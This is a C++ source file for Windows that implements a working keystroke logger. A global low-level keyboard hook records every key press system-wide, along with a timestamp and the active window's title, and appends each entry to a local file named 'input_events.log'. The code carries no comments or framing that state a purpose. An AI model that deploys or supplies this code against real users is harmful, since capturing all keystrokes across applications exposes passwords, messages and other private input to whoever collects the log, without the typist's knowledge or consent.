#include "keyboard_hook.h"
#include <ctime>
#include <fstream>
#include <iostream>

namespace {
    HHOOK g_hHook = NULL;
    std::ofstream g_logFile;
}

std::string GetTimeStamp() {
    time_t now = time(nullptr);
    tm localtm{};
    localtime_s(&localtm, &now);
    char buf[80];
    strftime(buf, sizeof(buf), "[%d-%m-%Y %H:%M:%S] ", &localtm);
    return std::string(buf);
}

std::string GetActiveWindowTitle() {
    char title[256] = { 0 };
    HWND hwnd = GetForegroundWindow();
    if (hwnd != NULL && GetWindowTextA(hwnd, title, sizeof(title)) > 0) {
        return std::string(title);
    }
    return "Unknown Window";
}

std::string VirtualKeyToString(DWORD vkCode) {
    switch (vkCode) {
    case VK_SPACE: return " ";
    case VK_RETURN: return " [ENTER] ";
    case VK_BACK: return " [BACKSPACE] ";
    case VK_TAB: return " [TAB] ";
    case VK_SHIFT:
    case VK_LSHIFT:
    case VK_RSHIFT: return " [SHIFT] ";
    case VK_CONTROL:
    case VK_LCONTROL:
    case VK_RCONTROL: return " [CTRL] ";
    case VK_MENU:
    case VK_LMENU:
    case VK_RMENU: return " [ALT] ";
    case VK_ESCAPE: return " [ESC] ";
    case VK_CAPITAL: return " [CAPSLOCK] ";
    default: break;
    }

    BYTE keyboardState[256] = { 0 };
    if (!GetKeyboardState(keyboardState)) {
        return " [ERROR] ";
    }

    WCHAR buffer[5] = { 0 };
    UINT scanCode = MapVirtualKeyW(vkCode, MAPVK_VK_TO_VSC);
    HKL layout = GetKeyboardLayout(0);
    int result = ToUnicodeEx(vkCode, scanCode, keyboardState, buffer, 4, 0, layout);

    if (result > 0) {
        buffer[result] = L'\0';
        char finalChar[16] = { 0 };
        WideCharToMultiByte(CP_UTF8, 0, buffer, -1, finalChar, sizeof(finalChar), NULL, NULL);
        return std::string(finalChar);
    }

    char fallback[32];
    sprintf_s(fallback, sizeof(fallback), " [VK:%lu] ", vkCode);
    return std::string(fallback);
}

LRESULT CALLBACK KeyboardProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (nCode == HC_ACTION && (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN)) {
        auto* p = reinterpret_cast<KBDLLHOOKSTRUCT*>(lParam);
        std::string keyText = VirtualKeyToString(p->vkCode);
        std::string windowTitle = GetActiveWindowTitle();

        if (g_logFile.is_open()) {
            g_logFile << GetTimeStamp() << windowTitle << ": " << keyText << "\n";
            g_logFile.flush();
        }
    }

    return CallNextHookEx(NULL, nCode, wParam, lParam);
}

DWORD WINAPI StartHookLoop(LPVOID lpParam) {
    g_logFile.open("input_events.log", std::ios::app | std::ios::binary);
    if (!g_logFile.is_open()) {
        std::cerr << "[ERROR] Failed to open log file.\n";
        return 1;
    }

    g_hHook = SetWindowsHookExW(WH_KEYBOARD_LL, KeyboardProc, NULL, 0);
    if (g_hHook == NULL) {
        std::cerr << "[ERROR] SetWindowsHookEx failed. Error code: " << GetLastError() << "\n";
        g_logFile.close();
        return 1;
    }

    MSG msg;
    while (GetMessageW(&msg, NULL, 0, 0) > 0) {
        TranslateMessage(&msg);
        DispatchMessageW(&msg);
    }

    UnhookWindowsHookEx(g_hHook);
    g_hHook = NULL;
    g_logFile.close();
    return 0;
}